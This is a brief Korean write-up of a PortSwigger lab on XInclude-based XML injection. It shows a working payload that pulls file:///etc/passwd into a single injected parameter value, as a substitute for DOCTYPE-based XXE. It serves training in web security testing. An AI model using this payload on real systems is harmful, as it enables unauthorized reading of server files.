# XInclude로 파일 읽어오기

- 원문: [Lab](https://portswigger.net/web-security/xxe/lab-xinclude-attack)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

XML 전체를 제어 못 하고 값 하나만 주입 가능. XInclude로 파일 읽기.

## 풀이

```
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/></foo>
```

해당 파라미터 값에 삽입.

## 포인트

- DOCTYPE을 못 넣는 상황에서 XInclude가 대안.
